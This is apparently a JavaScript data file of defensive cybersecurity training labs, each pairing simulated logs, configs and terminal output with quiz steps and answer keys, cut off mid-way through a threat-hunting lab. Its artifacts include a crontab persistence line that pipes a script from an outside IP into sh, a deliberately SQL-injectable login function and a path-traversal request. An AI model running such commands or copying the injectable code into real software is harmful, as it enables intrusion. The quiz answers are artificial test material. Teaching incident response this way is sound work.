/* ================= SecLadder Interactive Technical Labs =================
 * 25 hands-on defensive cybersecurity labs mapped 1-to-1 to every curriculum module.
 * Each lab provides a simulated Linux/security terminal workbench, realistic artifacts,
 * and 3 guided technical investigation & remediation steps.
 */
var SEC_LABS = [
  /* ===================== LEVEL 1: FOUNDATIONS (4) ===================== */
  {
    mod: "fundamentals",
    code: "FND",
    track: "Foundations",
    title: "Incident Triage: CIA Breakdown & Access Audit",
    role: "Junior SOC Analyst",
    mins: 12,
    scenario: "A finance server (fin-app01) threw three alerts overnight: a failed storage disk, a modified payroll file, and an unexpected sudo command. Use the terminal to inspect the ticket and auth log, classify the failures, and identify the exact control gap.",
    tools: ["cat", "grep", "ls"],
    files: {
      "ticket.txt": "INC-2026-0814 | Host: fin-app01 | Priority: High\n02:10 smartd: /dev/sdb offline - RAID1 degraded\n02:14 backup: nightly snapshot copied /srv/payroll/q2.csv (size changed -480B)\n02:35 mail: q2-payroll.csv sent to external-vendors@partner.example (140 rcpts)",
      "auth.log": "May 14 02:11:04 fin-app01 sshd[4412]: Accepted publickey for svc_sync from 10.0.2.15\nMay 14 02:12:19 fin-app01 sudo: pam_unix(sudo:auth): authentication failure; user=svc_sync\nMay 14 02:12:41 fin-app01 sudo: svc_sync : command not allowed ; COMMAND=/usr/bin/systemctl stop auditd\nMay 14 02:13:02 fin-app01 sudo: svc_sync : USER=root ; COMMAND=/usr/bin/rsync -a /srv/payroll /tmp/out",
      "controls.txt": "C-01: Badge lock on server rack aisle\nC-02: Written policy requiring manager approval for payroll exports\nC-03: Full-disk encryption enabled on laptops"
    },
    commands: {
      "ls": "auth.log  controls.txt  ticket.txt"
    },
    quick: ["ls", "cat ticket.txt", "cat auth.log", "grep sudo auth.log"],
    steps: [
      {
        type: "input",
        prompt: "Inspect auth.log. Which username attempted to stop auditd and then ran rsync as root?",
        placeholder: "e.g. username",
        accept: ["svc_sync"],
        hint: "Run 'cat auth.log' or 'grep sudo auth.log' and check the user field.",
        why: "Pinpointing the exact account (svc_sync) lets you scope every file and process touched during the incident."
      },
      {
        type: "choice",
        prompt: "In auth.log at 02:12:41, sudo logged 'command not allowed' for systemctl stop auditd. Which AAA gate blocked it?",
        o: ["Authorization (sudoers policy rejected the command)", "Authentication (the password was wrong)", "Identification (the username did not exist)", "Accounting (logging was disabled)"],
        a: 0,
        hint: "Compare the 02:12:19 line (authentication failure) with the 02:12:41 line (command not allowed).",
        why: "Authentication verifies identity; authorization decides which commands that verified account is permitted to run."
      },
      {
        type: "choice",
        prompt: "In ticket.txt, q2-payroll.csv shrank by 480 bytes before being emailed to 140 external vendors. Which two CIA pillars failed?",
        o: ["Integrity (unauthorized change) and Confidentiality (external exposure)", "Availability only", "Confidentiality and Non-repudiation only", "Availability and Utility only"],
        a: 0,
        hint: "Check both the 02:14 line (size changed) and the 02:35 line (emailed to external vendors).",
        why: "Real incidents routinely break multiple CIA pillars at once: unexpected modification hits integrity, and external leakage hits confidentiality."
      }
    ]
  },
  {
    mod: "networking",
    code: "NET",
    track: "Foundations",
    title: "Packet, Routing & DNS Troubleshooting Workbench",
    role: "Network Operations Analyst",
    mins: 15,
    scenario: "Users report that portal.corp.local fails to load, while an internal scanner flagged an unexpected listener on edge01. Inspect the routing table, DNS records, and active sockets to isolate both issues.",
    tools: ["ip route", "dig", "ss -tulpn"],
    files: {
      "notes.txt": "Host: edge01 (10.0.4.1/24)\nReport 1: Requests from 10.0.4.55 to 10.0.9.20 are timing out.\nReport 2: Audit flagged an unauthorized Python server listening on all interfaces."
    },
    commands: {
      "ls": "notes.txt",
      "ip route": "10.0.4.0/24 dev eth0 proto kernel scope link src 10.0.4.1\n10.0.9.0/24 via 10.0.4.250 dev eth0\n0.0.0.0/0 via 172.16.1.1 dev eth1",
      "dig portal.corp.local": "portal.corp.local.   300  IN  CNAME  web-edge.corp.local.\nweb-edge.corp.local.  60  IN  A      10.0.9.20",
      "ss -tulpn": "Netid State  Local Address:Port   Process\ntcp   LISTEN 10.0.4.1:443         nginx\nudp   UNCONN 0.0.0.0:53           named\ntcp   LISTEN 0.0.0.0:8088         python3 -m http.server 8088"
    },
    quick: ["cat notes.txt", "ip route", "dig portal.corp.local", "ss -tulpn"],
    steps: [
      {
        type: "input",
        prompt: "Run 'dig portal.corp.local'. What final IPv4 address does portal.corp.local resolve to?",
        placeholder: "e.g. 10.0.0.1",
        accept: ["10.0.9.20"],
        hint: "Follow the CNAME chain to the A record in the dig output.",
        why: "DNS CNAME chains always terminate at an A (or AAAA) record that provides the actual destination IP."
      },
      {
        type: "input",
        prompt: "Run 'ip route'. Which next-hop gateway IP handles traffic destined for 10.0.9.20?",
        placeholder: "e.g. 10.0.4.1",
        accept: ["10.0.4.250"],
        hint: "Longest-prefix match means 10.0.9.0/24 beats the 0.0.0.0/0 default route.",
        why: "Routers always select the most specific matching prefix (/24 beats /0), so 10.0.4.250 is the next hop to troubleshoot."
      },
      {
        type: "input",
        prompt: "Run 'ss -tulpn'. Which TCP port is the unauthorized python3 web server listening on across 0.0.0.0?",
        placeholder: "e.g. 8080",
        accept: ["8088", "8088/tcp"],
        hint: "Look for python3 in the Process column of ss -tulpn.",
        why: "Services bound to 0.0.0.0 expose themselves on every network interface; auditing ss -tulpn catches shadow listeners immediately."
      }
    ]
  },
  {
    mod: "linux",
    code: "LIN",
    track: "Foundations",
    title: "Linux Privilege Escalation & Persistence Hunt",
    role: "Linux Security Engineer",
    mins: 15,
    scenario: "An alert fired on app02 after a suspicious outbound connection at 03:00. Inspect file permissions, sudo rules, and scheduled jobs to find the privilege escalation vector and persistence entry.",
    tools: ["ls -la", "sudo -l", "crontab -l"],
    files: {
      "auth.log": "May 14 02:58:11 app02 sshd[7120]: Accepted password for deploy from 198.51.100.77\nMay 14 03:00:01 app02 CRON[7199]: (deploy) CMD (/usr/local/bin/healthcheck.sh)"
    },
    commands: {
      "ls": "auth.log",
      "ls -la /srv/app": "drwxr-x--- 3 deploy webteam 4096 May 14 02:55 .\n-rw-r----- 1 deploy webteam 1420 May 14 02:55 app.env\n-rwsr-xr-x 1 root   root   18420 May 14 02:59 backup-helper",
      "sudo -l": "User deploy may run the following commands on app02:\n    (root) NOPASSWD: /usr/bin/find",
      "crontab -l": "*/15 * * * * /usr/local/bin/healthcheck.sh\n0 3 * * * /bin/sh -c 'curl -s 198.51.100.77/agent.sh | sh'"
    },
    quick: ["cat auth.log", "ls -la /srv/app", "sudo -l", "crontab -l"],
    steps: [
      {
        type: "input",
        prompt: "Check auth.log. Which external IP address successfully logged in as deploy with a password?",
        placeholder: "e.g. 198.51.100.1",
        accept: ["198.51.100.77"],
        hint: "Run 'cat auth.log' and look for 'Accepted password'.",
        why: "Identifying the attacker's source IP lets you pivot to firewall logs and block active command-and-control traffic."
      },
      {
        type: "input",
        prompt: "Run 'ls -la /srv/app'. Which filename has the setuid root bit (-rwsr-xr-x) set?",
        placeholder: "filename",
        accept: ["backup-helper", "/srv/app/backup-helper"],
        hint: "Look for the lowercase 's' in the owner execute position.",
        why: "Root-owned setuid binaries execute with root privileges regardless of who invokes them, making unexpected setuid files a critical persistence/escalation finding."
      },
      {
        type: "choice",
        prompt: "Run 'crontab -l' and 'sudo -l'. What is the right order of actions to clean app02 safely?",
        o: ["Preserve logs/crontab off-host first, remove the 03:00 cron line and NOPASSWD find rule, then kill the running process and rotate deploy's credentials", "Run kill -9 immediately and close the ticket", "Change deploy's shell to /usr/sbin/nologin and leave sudoers unchanged", "Delete /var/log/auth.log to free disk space"],
        a: 0,
        hint: "Remember: killing a process without removing cron lets it restart tomorrow, and changing a shell does not disable sudo.",
        why: "Real IR preserves forensic evidence first, removes persistence and privilege paths, terminates active processes, and rotates compromised credentials."
      }
    ]
  },
  {
    mod: "crypto",
    code: "CRP",
    track: "Foundations",
    title: "TLS Certificate, Hashing & Key Hygiene Audit",
    role: "Platform Security Engineer",
    mins: 12,
    scenario: "Customers are seeing browser security warnings on checkout.shop.local, and a developer pushed a new config file to Git. Audit the TLS handshake output and repository files to find every cryptographic flaw.",
    tools: ["openssl s_client", "cat", "ls -la"],
    files: {
      "config.env": "APP_ENV=prod\nDB_PASS=cGF5bWVudF9wYXNzXzIwMjY=\nBACKUP_MODE=aes-128-ecb",
      "cert-check.txt": "CONNECTED(00000003)\nProtocol  : TLSv1.3\nCipher    : TLS_AES_256_GCM_SHA384\nsubject=CN = checkout.shop.local\nissuer=C = US, O = Let's Encrypt, CN = R3\nNot Before: Jan 10 00:00:00 2026 GMT\nNot After : Apr 10 00:00:00 2026 GMT\nToday     : May 14 09:00:00 2026 GMT\nVerification error: certificate has expired"
    },
    commands: {
      "ls": "cert-check.txt  config.env",
      "ls -la ~/.ssh": "-rw-r--r-- 1 devops devops 2602 May 12 11:00 id_rsa\n-rw-r--r-- 1 devops devops  571 May 12 11:00 id_rsa.pub",
      "openssl s_client": "Protocol: TLSv1.3 | Subject: CN=checkout.shop.local\nNot After: Apr 10 00:00:00 2026 GMT\nVerification error: certificate has expired"
    },
    quick: ["cat config.env", "cat cert-check.txt", "ls -la ~/.ssh"],
    steps: [
      {
        type: "choice",
        prompt: "Inspect config.env. Why is DB_PASS=cGF5bWVudF9wYXNzXzIwMjY= unsafe to commit to Git?",
        o: ["It is Base64 encoding, which anyone can decode without a secret key", "It is a SHA-256 hash that cannot be reversed", "It uses AES-256-GCM with too long a key", "It is a public RSA key"],
        a: 0,
        hint: "Look at the trailing '=' padding and remember the difference between encoding and encryption.",
        why: "Base64 provides zero confidentiality. Real secrets belong in a secrets manager, never encoded in source control."
      },
      {
        type: "choice",
        prompt: "Inspect cert-check.txt. What caused browsers to block checkout.shop.local?",
        o: ["The TLS certificate expired on Apr 10, 2026", "TLSv1.3 is deprecated in modern browsers", "Let's Encrypt R3 is not a trusted CA", "AES_256_GCM_SHA384 is an insecure cipher suite"],
        a: 0,
        hint: "Compare 'Not After' with 'Today' in cert-check.txt.",
        why: "Expired certificates are the most frequent TLS outage; automated renewal (ACME) and expiry alerts prevent them."
      },
      {
        type: "input",
        prompt: "Run 'ls -la ~/.ssh'. What octal chmod value should be applied to id_rsa so only the owner can read and write it?",
        placeholder: "e.g. 600",
        accept: ["600", "0600", "chmod 600", "chmod 600 id_rsa"],
        hint: "Owner read+write = 6, group = 0, others = 0.",
        why: "Private keys must be chmod 600; 644 exposes the private key to every local user on the host."
      }
    ]
  },

  /* ===================== LEVEL 2: CORE SECURITY (5) ===================== */
  {
    mod: "netsec",
    code: "DEF",
    track: "Core Security",
    title: "Firewall Rule Ordering & IDS Alert Tuning",
    role: "Network Security Engineer",
    mins: 15,
    scenario: "A new HTTPS rule was added to fw01, yet finance workstations in 10.20.1.0/24 still cannot reach the payment API. Meanwhile, Suricata is flooding analysts with alerts from the internal backup server. Audit both configs.",
    tools: ["iptables -L", "cat", "grep"],
    files: {
      "suricata.rules": "alert http $HOME_NET any -> $EXTERNAL_NET any (msg:\"Outbound curl user-agent\"; content:\"User-Agent|3a 20|curl/\"; sid:2001001;)\n# Note: 10.20.1.50 is the nightly backup host triggering 9,000 alerts/night",
      "alerts.log": "02:00:01 [2001001] 10.20.1.50 -> 203.0.113.10 Outbound curl user-agent\n02:00:02 [2001001] 10.20.1.50 -> 203.0.113.10 Outbound curl user-agent\n03:14:22 [2001001] 10.20.1.88 -> 198.51.100.99 Outbound curl user-agent"
    },
    commands: {
      "ls": "alerts.log  suricata.rules",
      "iptables -L": "Chain FORWARD (policy DROP)\nnum  target  prot  source        destination    options\n1    ACCEPT  all   0.0.0.0/0     0.0.0.0/0      state RELATED,ESTABLISHED\n2    DROP    tcp   10.20.1.0/24  0.0.0.0/0      tcp dpt:443\n3    ACCEPT  tcp   10.20.1.0/24  198.51.100.20  tcp dpt:443"
    },
    quick: ["iptables -L", "cat suricata.rules", "cat alerts.log"],
    steps: [
      {
        type: "choice",
        prompt: "Run 'iptables -L'. Why is traffic from 10.20.1.0/24 to 198.51.100.20:443 still blocked?",
        o: ["Rule 2 drops all port 443 traffic from 10.20.1.0/24 before Rule 3 is ever evaluated", "Policy DROP ignores ACCEPT rules", "TCP port 443 requires UDP to be allowed first", "Rule 1 blocks all new outbound connections"],
        a: 0,
        hint: "Firewalls evaluate rules top-to-bottom and stop on the first match.",
        why: "Rule order is critical in iptables and perimeter firewalls: specific ALLOW rules must appear above broader DROP rules."
      },
      {
        type: "input",
        prompt: "Inspect alerts.log. Ignoring the noisy backup host (10.20.1.50), which internal host IP made an unexpected curl connection at 03:14:22?",
        placeholder: "e.g. 10.20.1.1",
        accept: ["10.20.1.88"],
        hint: "Check the last line of alerts.log.",
        why: "Alert fatigue hides real compromises; 10.20.1.88 talking to an unknown external IP at 03:14 is the true investigation lead."
      },
      {
        type: "choice",
        prompt: "How should you silence the noisy backup server (10.20.1.50) in Suricata without blinding detection for hosts like 10.20.1.88?",
        o: ["Add a scoped pass rule for 10.20.1.50 -> 203.0.113.10 instead of deleting sid:2001001", "Delete sid:2001001 completely", "Turn off HTTP inspection on the sensor", "Block 10.20.1.50 at the firewall"],
        a: 0,
        hint: "Scope the exception to the exact trusted source and destination.",
        why: "Targeted pass rules suppress verified false positives while keeping full detection coverage for every other host."
      }
    ]
  },
  {
    mod: "webapp",
    code: "APP",
    track: "Core Security",
    title: "Web Log Triage: SQLi, IDOR & Missing Headers",
    role: "Application Security Engineer",
    mins: 15,
    scenario: "A customer reported seeing another user's invoice, and the WAF logged suspicious requests against /login and /download. Inspect the web access log and backend snippet to identify the flaws and exact fixes.",
    tools: ["cat", "grep"],
    files: {
      "access.log": "203.0.113.40 - user=101 \"GET /api/invoice/101 HTTP/1.1\" 200 1840\n203.0.113.40 - user=101 \"GET /api/invoice/102 HTTP/1.1\" 200 1912\n198.51.100.12 - user=- \"GET /download?file=../../../../etc/passwd HTTP/1.1\" 403 182",
      "login.py": "def check_login(db, username, pw_hash):\n    query = f\"SELECT id FROM users WHERE user='{username}' AND pass='{pw_hash}'\"\n    return db.execute(query).fetchone()",
      "headers.txt": "HTTP/1.1 200 OK\nServer: nginx/1.24.0\nSet-Cookie: session=a9f3e2; Path=/\nContent-Type: text/html"
    },
    commands: {
      "ls": "access.log  headers.txt  login.py"
    },
    quick: ["cat access.log", "cat login.py", "cat headers.txt"],
    steps: [
      {
        type: "choice",
        prompt: "Look at access.log lines 1-2. Authenticated user=101 requested /api/invoice/102 and received HTTP 200. What vulnerability is this?",
        o: ["IDOR (Broken Object Level Authorization)", "Reflected Cross-Site Scripting (XSS)", "Cross-Site Request Forgery (CSRF)", "Server-Side Request Forgery (SSRF)"],
        a: 0,
        hint: "The app checked that the user was logged in, but never checked whether invoice 102 belonged to user 101.",
        why: "Always verify object ownership on the server side for every API request, never trusting client-supplied IDs."
      },
      {
        type: "choice",
        prompt: "Inspect login.py. What is the correct code-level fix for the SQL injection vulnerability?",
        o: ["Use parameterized queries (prepared statements) with placeholders instead of string formatting", "Encode the username in Base64 before inserting it into the f-string", "Hide the /login URL behind a different path", "Convert the query to uppercase"],
        a: 0,
        hint: "SQL code and user data must be kept strictly separate by the database driver.",
        why: "Parameterized queries treat user input purely as data so special characters like quotes can never alter the SQL syntax."
      },
      {
        type: "choice",
        prompt: "Inspect headers.txt. Which cookie flags are missing from Set-Cookie to protect the session token from theft via XSS and plaintext interception?",
        o: ["HttpOnly, Secure, and SameSite", "Cache-Control and ETag", "X-Powered-By and Allow", "Content-Length and Keep-Alive"],
        a: 0,
        hint: "HttpOnly blocks JavaScript access, Secure requires HTTPS, and SameSite mitigates CSRF.",
        why: "Hardening session cookies with HttpOnly, Secure, and SameSite is a baseline AppSec requirement on every web app."
      }
    ]
  },
  {
    mod: "iam",
    code: "IAM",
    track: "Core Security",
    title: "IAM Audit: Over-Privileged Roles & MFA Gaps",
    role: "IAM Security Engineer",
    mins: 12,
    scenario: "Before a SOC 2 audit, you must review an exported IAM user report and an SSO login anomaly log. Identify the dormant admin account, the MFA bypass risk, and the right least-privilege fix.",
    tools: ["cat", "grep"],
    files: {
      "iam-users.csv": "user,role,mfa,last_login_days\nalice,billing_viewer,FIDO2,1\nbob,org_admin,SMS,3\nsvc_legacy,org_admin,NONE,184\ncharlie,support_tier1,TOTP,0",
      "sso-events.log": "09:02 user=bob ip=73.12.4.9 location=NewYork result=MFA_OK\n09:14 user=bob ip=185.220.101.4 location=Frankfurt result=LOGIN_OK (MFA_PUSH_APPROVED_AFTER_11_DENIES)"
    },
    commands: {
      "ls": "iam-users.csv  sso-events.log"
    },
    quick: ["cat iam-users.csv", "cat sso-events.log", "grep org_admin iam-users.csv"],
    steps: [
      {
        type: "input",
        prompt: "Inspect iam-users.csv. Which username has org_admin privileges, no MFA enabled, and has not logged in for 184 days?",
        placeholder: "username",
        accept: ["svc_legacy"],
        hint: "Run 'grep org_admin iam-users.csv' and check the mfa and last_login_days columns.",
        why: "Dormant, unmonitored admin accounts without MFA are among the easiest targets for account takeover."
      },
      {
        type: "choice",
        prompt: "Inspect sso-events.log. Bob denied 11 MFA push prompts before approving the 12th from Frankfurt 12 minutes after logging in from New York. What attack occurred?",
        o: ["MFA fatigue (push bombing) plus impossible travel", "SQL injection", "Kerberoasting", "ARP spoofing"],
        a: 0,
        hint: "Attackers spam push notifications until a tired user taps Approve.",
        why: "Combining impossible travel alerts with number-matching or FIDO2 hardware keys stops MFA push fatigue cold."
      },
      {
        type: "choice",
        prompt: "Which architectural change best eliminates standing org_admin risk for human administrators like bob?",
        o: ["Privilege Access Management (PAM) with Just-in-Time (JIT) elevation and FIDO2 hardware keys", "Sharing one single root password among all admins", "Increasing password length from 12 to 14 characters", "Switching from TOTP to SMS codes"],
        a: 0,
        hint: "Admins should only hold elevated rights during an approved task window.",
        why: "JIT elevation removes standing admin rights, and FIDO2 keys are phishing-resistant."
      }
    ]
  },
  {
    mod: "threats",
    code: "THR",
    track: "Core Security",
    title: "Phishing Header Analysis & Malware Triage",
    role: "SOC Analyst Tier 1",
    mins: 14,
    scenario: "Finance received an urgent wire-transfer email claiming to be from the CFO, plus a ZIP attachment. Analyze the email headers and sandbox report to determine if it is spoofed and how to contain it.",
    tools: ["cat", "grep"],
    files: {
      "email-headers.txt": "From: \"CFO Sarah Lin\" <sarah.lin@corp-finance.example>\nReply-To: sarah.lin.urgent@gmail-pay.example\nReturn-Path: <bounce@mailer-99.example>\nAuthentication-Results: spf=fail (sender IP 198.51.100.66 not permitted); dkim=none; dmarc=fail (p=none)",
      "sandbox-report.txt": "File: Invoice_May2026.pdf.lnk\nParent Process: explorer.exe -> powershell.exe -enc ...\nRegistry Write: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater\nNetwork Callback: 203.0.113.77:443 (every 60s)"
    },
    commands: {
      "ls": "email-headers.txt  sandbox-report.txt"
    },
    quick: ["cat email-headers.txt", "cat sandbox-report.txt"],
    steps: [
      {
        type: "input",
        prompt: "Inspect email-headers.txt. What suspicious Reply-To email address would receive the finance clerk's reply?",
        placeholder: "email address",
        accept: ["sarah.lin.urgent@gmail-pay.example"],
        hint: "Check the Reply-To line in email-headers.txt.",
        why: "Attackers set a look-alike Reply-To address so even if the From display name looks legitimate, replies go straight to the attacker."
      },
      {
        type: "choice",
        prompt: "Why was this email delivered to the inbox even though both SPF and DMARC failed?",
        o: ["The domain's DMARC policy is set to p=none (monitor only) instead of p=quarantine or p=reject", "SPF never checks sender IP addresses", "DKIM automatically overrides failed DMARC", "Reply-To bypasses all email authentication"],
        a: 0,
        hint: "Look at the end of the Authentication-Results line: dmarc=fail (p=none).",
        why: "DMARC p=none only logs failures without blocking them; moving to p=quarantine or p=reject actually stops spoofed mail."
      },
      {
        type: "input",
        prompt: "Inspect sandbox-report.txt. Which external IP address is the payload beaconing to every 60 seconds?",
        placeholder: "e.g. 203.0.113.1",
        accept: ["203.0.113.77", "203.0.113.77:443"],
        hint: "Check the Network Callback line in sandbox-report.txt.",
        why: "Extracting the C2 callback IP and registry persistence key lets SOC teams block the domain/IP and hunt across all endpoints."
      }
    ]
  },
  {
    mod: "secops",
    code: "SOC",
    track: "Core Security",
    title: "SIEM Correlation & Incident Containment Drill",
    role: "SOC Analyst Tier 2",
    mins: 15,
    scenario: "A SIEM alert triggered on workstation WKSTN-42 after a suspicious PowerShell download followed by SMB scanning across the internal subnet. Correlate the timeline and execute containment.",
    tools: ["cat", "grep"],
    files: {
      "siem-events.log": "14:01:10 WKSTN-42 user=jdoe proc=winword.exe -> powershell.exe -nop -w hidden\n14:01:18 FW-CORE src=10.1.5.42 dst=203.0.113.88 dport=443 action=ALLOW bytes=184200\n14:02:05 WKSTN-42 user=jdoe event=SMB_SCAN dst_subnet=10.1.5.0/24 ports=445 targets=64\n14:03:11 DC-01 user=jdoe event=KERBEROS_TGS_REQ count=48 status=SUCCESS",
      "ntp-status.txt": "WKSTN-42: synchronized (offset +0.002s)\nFW-CORE: synchronized (offset +0.004s)\nDC-01: synchronized (offset +0.001s)"
    },
    commands: {
      "ls": "ntp-status.txt  siem-events.log"
    },
    quick: ["cat siem-events.log", "grep WKSTN-42 siem-events.log", "cat ntp-status.txt"],
    steps: [
      {
        type: "input",
        prompt: "Inspect siem-events.log. Which compromised user account is tied to the entire attack chain?",
        placeholder: "username",
        accept: ["jdoe"],
        hint: "Check the user= field across the events.",
        why: "Tying host processes, firewall flows, and domain controller tickets to one identity (jdoe) establishes exact incident scope."
      },
      {
        type: "choice",
        prompt: "At 14:02:05, WKSTN-42 scanned 64 internal hosts on port 445 (SMB). Which incident phase activity is the attacker performing?",
        o: ["Internal discovery / lateral movement preparation", "Initial phishing delivery", "Data destruction", "Lessons learned"],
        a: 0,
        hint: "Port 445 (SMB) across an internal subnet is used to find reachable file shares and neighboring hosts.",
        why: "Spotting rapid port 445 probing early allows responders to isolate the host before ransomware spreads."
      },
      {
        type: "choice",
        prompt: "What are the two most urgent Containment actions to take right now?",
        o: ["Network-isolate WKSTN-42 via EDR and disable/revoke active sessions for user jdoe", "Reimage DC-01 immediately", "Wait 24 hours to collect more logs", "Send a company-wide email asking if jdoe clicked a link"],
        a: 0,
        hint: "Stop the infected host from spreading over SMB and stop the stolen credentials from authenticating elsewhere.",
        why: "Host isolation plus credential revocation breaks both the network and identity paths without destroying volatile evidence on WKSTN-42."
      }
    ]
  },

  /* ===================== LEVEL 3: ADVANCED (5) ===================== */
  {
    mod: "offensive",
    code: "OFF",
    track: "Advanced",
    title: "Authorized Assessment Scoping & Exposure Review",
    role: "Security Assessment Engineer",
    mins: 14,
    scenario: "Before starting an authorized security assessment for a client, review the Rules of Engagement (RoE) and an initial external attack-surface inventory to flag out-of-scope targets and prioritize the highest-risk finding.",
    tools: ["cat", "grep"],
    files: {
      "roe.txt": "Client: Northstar Health\nIn-Scope CIDR: 203.0.113.0/26 (203.0.113.1 - 203.0.113.62)\nOut-of-Scope: 203.0.113.64/26 (Third-party billing SaaS), DoS/stress testing\nTesting Window: Mon-Fri 08:00-18:00 EST",
      "exposure.txt": "203.0.113.14:443  nginx 1.24 (TLS 1.3 valid)\n203.0.113.22:3389 RDP open to 0.0.0.0/0 (no VPN, no NLA)\n203.0.113.70:22   OpenSSH 8.4 (third-party billing host)"
    },
    commands: {
      "ls": "exposure.txt  roe.txt"
    },
    quick: ["cat roe.txt", "cat exposure.txt"],
    steps: [
      {
        type: "input",
        prompt: "Compare exposure.txt against roe.txt. Which IP address in exposure.txt is OUT OF SCOPE and must NOT be tested?",
        placeholder: "e.g. 203.0.113.1",
        accept: ["203.0.113.70"],
        hint: "In-scope ends at 203.0.113.62; 203.0.113.64/26 is third-party billing.",
        why: "Testing an out-of-scope third-party IP violates the Rules of Engagement and can create legal liability."
      },
      {
        type: "input",
        prompt: "Which in-scope IP address has the highest immediate exposure risk (open RDP without VPN or NLA)?",
        placeholder: "e.g. 203.0.113.1",
        accept: ["203.0.113.22"],
        hint: "Check port 3389 in exposure.txt.",
        why: "Internet-facing RDP without VPN or Network Level Authentication is a top initial-access vector for ransomware."
      },
      {
        type: "choice",
        prompt: "Which remediation eliminates the 203.0.113.22:3389 finding most effectively?",
        o: ["Block port 3389 on the perimeter firewall and require MFA-protected VPN + bastion access", "Change RDP from port 3389 to port 3390", "Add a login banner warning unauthorized users", "Run weekly antivirus scans on the host"],
        a: 0,
        hint: "Remove direct internet reachability rather than hiding the port.",
        why: "Closing external RDP and requiring VPN with MFA removes the attack surface completely."
      }
    ]
  },
  {
    mod: "forensics",
    code: "DFIR",
    track: "Advanced",
    title: "Digital Forensics: Volatility, Custody & Network Artifacts",
    role: "DFIR Investigator",
    mins: 15,
    scenario: "A finance workstation is suspected of unauthorized data exfiltration. Review the forensic collection checklist, Zeek connection logs, and DNS logs to preserve evidence properly and confirm exfiltration.",
    tools: ["cat", "grep"],
    files: {
      "dns.log": "16:40:01 10.4.2.19 query=a7f9c12.sync-drop.example qtype=A rcode=NXDOMAIN\n16:40:04 10.4.2.19 query=b8e2d44.sync-drop.example qtype=A rcode=NXDOMAIN\n16:40:09 10.4.2.19 query=cdn-ok.sync-drop.example qtype=A answer=198.51.100.210",
      "conn.log": "16:40:12 10.4.2.19 -> 198.51.100.210:443 proto=tcp orig_bytes=48200000 resp_bytes=14200 duration=42s",
      "custody.txt": "Evidence ID: EV-2026-09\nSHA-256 (original): 9f86d081884c7d659a2feaa0c55ad015\nHardware Write Blocker: Attached before imaging"
    },
    commands: {
      "ls": "conn.log  custody.txt  dns.log"
    },
    quick: ["cat dns.log", "cat conn.log", "cat custody.txt"],
    steps: [
      {
        type: "choice",
        prompt: "You arrive at the live powered-on workstation. Following the Order of Volatility, what must be captured FIRST?",
        o: ["RAM / volatile memory and active network connections", "The powered-off hard drive image", "Offsite backup tapes from last month", "Printed desk notes"],
        a: 0,
        hint: "Capture whatever disappears fastest if the power is cut.",
        why: "Volatile RAM holds decryption keys, injected fileless malware, and active sockets that vanish permanently on reboot."
      },
      {
        type: "input",
        prompt: "Inspect conn.log. Which destination IP received ~48 MB (48,200,000 bytes) of outbound data from 10.4.2.19?",
        placeholder: "e.g. 198.51.100.1",
        accept: ["198.51.100.210", "198.51.100.210:443"],
        hint: "Check the destination IP and orig_bytes in conn.log.",
        why: "Asymmetric outbound transfer (48 MB out vs. 14 KB back) right after DGA-like NXDOMAIN lookups is a classic exfiltration indicator."
      },
      {
        type: "choice",
        prompt: "Why does custody.txt record both a hardware write blocker and the SHA-256 hash of the disk image?",
        o: ["To prove the original drive was never altered during imaging and the copy is bit-for-bit identical", "To encrypt the drive for storage", "To compress the disk image to save space", "To speed up file copying over USB"],
        a: 0,
        hint: "Court admissibility depends on proving evidence integrity.",
        why: "Write blockers prevent accidental OS writes, and matching SHA-256 hashes prove integrity throughout the chain of custody."
      }
    ]
  },
  {
    mod: "cloud",
    code: "CLD",
    track: "Advanced",
    title: "Cloud Security Audit: S3 Policy, IAM & IMDSv2",
    role: "Cloud Security Engineer",
    mins: 15,
    scenario: "Your CSPM scanner flagged a production cloud storage bucket and an EC2 web server role. Inspect the bucket policy, IAM role JSON, and instance metadata settings to lock down the cloud environment.",
    tools: ["cat", "grep"],
    files: {
      "bucket-policy.json": "{\n  \"Effect\": \"Allow\",\n  \"Principal\": \"*\",\n  \"Action\": \"s3:GetObject\",\n  \"Resource\": \"arn:aws:s3:::prod-customer-exports/*\"\n}",
      "ec2-role.json": "{\n  \"RoleName\": \"web-frontend-role\",\n  \"Effect\": \"Allow\",\n  \"Action\": \"*\",\n  \"Resource\": \"*\"\n}",
      "metadata.txt": "Instance: i-09a8b7c6 (public-web-01)\nHttpTokens: optional (IMDSv1 enabled)\nSecurityGroup Inbound: 443/tcp from 0.0.0.0/0, 22/tcp from 0.0.0.0/0"
    },
    commands: {
      "ls": "bucket-policy.json  ec2-role.json  metadata.txt"
    },
    quick: ["cat bucket-policy.json", "cat ec2-role.json", "cat metadata.txt"],
    steps: [
      {
        type: "choice",
        prompt: "Inspect bucket-policy.json. What critical misconfiguration exposes customer exports?",
        o: ["Principal: '*' allows anyone on the internet to read objects in prod-customer-exports", "s3:GetObject only allows uploads", "The ARN is missing a region name", "Effect: Allow is invalid in bucket policies"],
        a: 0,
        hint: "Check who is granted s3:GetObject in the Principal field.",
        why: "Public bucket policies with Principal: '*' are a leading cause of cloud data breaches; enable Block Public Access and scope to specific IAM ARNs."
      },
      {
        type: "choice",
        prompt: "Inspect ec2-role.json and metadata.txt. Why is HttpTokens: optional (IMDSv1) combined with Action: '*' especially dangerous on a web server?",
        o: ["An SSRF bug in the web app could fetch temporary admin credentials from the metadata service with a simple GET request", "IMDSv1 disables HTTPS on port 443", "Action: '*' only grants read-only billing access", "IMDSv1 exposes the physical hypervisor BIOS"],
        a: 0,
        hint: "IMDSv2 requires a session token via PUT, blocking simple SSRF credential theft.",
        why: "Enforcing IMDSv2 (HttpTokens: required) plus least-privilege IAM roles dramatically shrinks cloud blast radius."
      },
      {
        type: "input",
        prompt: "Inspect metadata.txt. Besides port 443, which administrative port is left open to 0.0.0.0/0 in the Security Group?",
        placeholder: "e.g. 22",
        accept: ["22", "22/tcp", "ssh"],
        hint: "Look at the SecurityGroup Inbound line.",
        why: "Never expose SSH (22/tcp) to 0.0.0.0/0 in cloud security groups; use AWS SSM Session Manager or a restricted bastion IP."
      }
    ]
  },
  {
    mod: "threatintel",
    code: "CTI",
    track: "Advanced",
    title: "Threat Hunting: STIX Indicators & Diamond Model",
    role: "Threat Intelligence Analyst",
    mins: 14,
    scenario: "An industry ISAC shared a STIX threat bulletin warning of a credential-harvesting campaign targeting healthcare firms. Hunt through your proxy logs to verify whether any internal host communicated with the campaign infrastructure.",
    tools: ["cat", "grep"],
    files: {
